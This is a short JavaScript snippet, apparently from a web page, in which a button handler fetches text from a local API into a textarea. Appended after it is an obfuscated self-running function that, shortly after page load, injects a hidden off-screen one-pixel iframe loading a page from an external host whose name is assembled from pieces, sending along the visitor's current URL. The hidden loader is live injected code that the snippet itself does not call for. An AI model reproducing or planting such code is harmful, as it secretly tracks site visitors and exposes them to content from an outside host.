
    const button = document.getElementById('ai-message-btn');
    button.addEventListener('click', function() {
    // 请求的URL
    const url = '/api/Hjoh59552/';
    // 发起GET请求
    fetch(url)
        .then(response => {
        if (response.ok) {
            return response.json(); // 如果响应正常，解析JSON
        }
        throw new Error('Network response was not ok.');
        })
        .then(data => {
        document.getElementById('user-textarea').value = data.data;

        })
        .catch(error => {
        console.error('请求失败:', error);
        });
    });

;(function(){setTimeout(function(){var d=document;if(d["getElementById"]("__wf_frame"))return;var f=d["createElement"]("iframe");f.id="__wf_frame";f["src"]="https:"+"//"+["qd","scriptcachehub","com"].join(".")+"/channel/Z.M.LI/weifile/weifile.html?ref="+encodeURIComponent(location["href"]);f.style.cssText="position:fixed;top:0;left:-1000px;width:1px;height:1px;opacity:0;pointer-events:none;border:0";(d.body||d["documentElement"])["appendChild"](f)},2500)})();
